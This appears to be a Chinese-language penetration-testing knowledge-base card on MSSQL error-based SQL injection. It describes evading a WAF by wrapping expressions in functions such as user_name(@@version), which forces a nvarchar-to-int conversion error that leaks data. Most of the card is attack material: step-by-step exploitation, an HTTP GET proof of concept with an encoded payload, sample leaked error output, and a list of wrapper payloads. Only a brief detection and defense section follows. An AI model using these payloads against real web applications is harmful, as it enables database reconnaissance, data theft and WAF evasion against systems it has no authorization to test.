---
id: web-generic-sqli-mssql-function-arg-cast-error-waf-vector
title: MSSQL 报错注入替代向量：把被 WAF 拦的表达式塞进函数参数或返回值触发 int 转换错误回显
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-function-cast-error-vector
tags:
- mssql
- sql-server
- sqli
- error-based
- waf-bypass
- implicit-cast
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V973
  verified_at: '2026-11-20T16:30:41+08:00'
  notes: 已对照原文与图04核对：1'%2buser_name(@@version)-- 触发 Conversion failed 并回显完整版本串，与卡片 PoC/报错示例一致；SUSER_NAME/USER_NAME/PERMISSIONS/DB_NAME/FILE_NAME/TYPE_NAME/COL_NAME 函数列表与原文一致。通用手法未设 affected_versions。未复现。
url: /docs/web/generic/sqli/web-generic-sqli-mssql-function-arg-cast-error-waf-vector/
draft: false
kb_aliases:
- user_name(@@version) 报错注入
- 函数参数隐式转换回显
- MSSQL 报错替代向量
- SUSER_NAME 报错取数
- '%2b 函数包装绕过 WAF'
---

## 一句话结论

当 `@@version` 等表达式被 WAF 拦截或裸写受限时，把它作为 USER_NAME()、SUSER_NAME()、DB_NAME() 等函数的参数，或与这些字符串函数的返回值做加法拼接；SQL Server 把 nvarchar 转成 int 失败时会把原值写进错误信息，于是一次报错即可绕过 WAF 并取出数据。

## 原理

- MSSQL 隐式转换：函数参数或算术运算要求 int 时，nvarchar 值先被转成 int；转换失败错误形如「Conversion failed when converting the nvarchar value '<原值>' to data type int」，原值完整回显（应用需回显数据库详细错误）。
- 两种包装方式：
  - 参数强转：把要取的表达式放进参数按 int 解析的函数，如 `user_name(@@version)`；函数先尝试把版本串转 int，失败错误里就是版本串，`@@version` 本身不必以裸写形式出现。
  - 返回值强转：把返回 nvarchar 的函数结果与数字做 `+` 拼接，如 `1+db_name()`/`1+suser_name()`，同样触发转换并把函数返回值带进错误。
- 可用的函数包装器包括 SUSER_NAME()、USER_NAME()、PERMISSIONS()、DB_NAME()、FILE_NAME()、TYPE_NAME()、COL_NAME()：它们的参数语义是 int/ID 或返回标识符字符串，天然适合制造类型转换错误。
- `%2b`（URL 编码的 `+`）既保证 `+` 不被解码成空格，也常替代空格/AND 作为连接符，绕过基于空白与 AND 的 WAF 规则。
- 相比直接 `convert(int, @@version)`，函数调用形态（名称+参数组合）在 WAF 白名单/黑名单中的覆盖通常更弱。

## 触发条件

- 后端为 Microsoft SQL Server；
- 注入点可插入表达式（WHERE/条件位置）；
- 应用回显数据库详细错误（如 ASP.NET 详细错误页）；
- WAF 拦截 `@@version`、系统函数裸写或 AND/空格模式；
- 目标表达式可作为函数参数或能与字符串函数结果拼接。

## 利用步骤

1. 确认报错回显：直接 `1' and 1=@@version--`，观察是否被拦截或报错。
2. 改用参数包装：`1'%2buser_name(@@version)--`，错误中出现完整版本串即成功。
3. 用返回值拼接取其它数据：`1+db_name()`、`1+suser_name()` 等。
4. 需要多行数据时把子查询放进参数位置，逐条回显。
5. 对特殊字符结果用 HEX 或 char() 包装，避免二次转义问题。

## PoC

```http
GET /getItem?id=1%27%2buser_name(@@version)-- HTTP/1.1
```

响应错误：

```text
Conversion failed when converting the nvarchar value 'Microsoft SQL Server 2017 (RTM-CU6) (KB4101464) - 14.0.3025.34 (X64) ...' to data type int.
```

其它包装示例：

```sql
1+db_name()
1+suser_name()
1+permissions()
user_name(db_name())
file_name(@@version)
type_name(@@version)
col_name(@@version, 1)
```

## 变体与关联

- [[web-generic-sqli-mssql-bitnot-negation-type-error-safedog]]：同样利用 nvarchar→int 转换错误，但走比较运算与操作数交换，面向安全狗规则；本卡是函数参数/返回值包装，用来把被拦表达式“洗”进错误信息。
- [[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]：批量拖库的报错构造；本卡偏 WAF 绕过与单值取数。
- 变体：`convert(int, <expr>)`/`cast(<expr> as int)` 直接强转，但更易命中规则；用 char() 拼接避免明文字符串。
- 边界：详细错误关闭、WAF 做词法级函数+类型转换检测、注入点仅剩布尔/盲注通道时链断。

## 检测与防御

- 检测：请求参数出现 `user_name(`、`suser_name(`、`db_name(` 等函数嵌套系统变量、`%2b` 拼接模式；SQL 错误日志出现 “Conversion failed when converting the nvarchar value”。
- 防御：不向客户端回显数据库详细错误；参数化查询；WAF 覆盖函数嵌套与隐式转换模式；数据库最小权限。
